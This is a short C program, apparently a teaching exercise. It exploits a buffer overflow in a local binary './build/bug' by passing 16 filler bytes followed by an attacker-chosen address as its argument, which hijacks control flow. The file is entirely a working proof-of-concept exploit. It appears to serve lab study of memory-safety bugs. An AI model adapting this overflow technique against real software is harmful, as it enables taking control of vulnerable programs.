#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

int main(int argc, char **argv)
{
    if (argc != 2) {
        fprintf(stderr, "usage: %s <hacker-address>\n", argv[0]);
        return 2;
    }

    const uintptr_t hacker_address = (uintptr_t)strtoull(argv[1], NULL, 0);
    char code[sizeof(uintptr_t) + 17];
    memset(code, 'A', 16);
    memcpy(code + 16, &hacker_address, sizeof(hacker_address));
    code[sizeof(code) - 1] = '\0';
    char *const child_argv[] = {"./build/bug", code, NULL};
    execv(child_argv[0], child_argv);
    perror("execv");
    return 1;
}
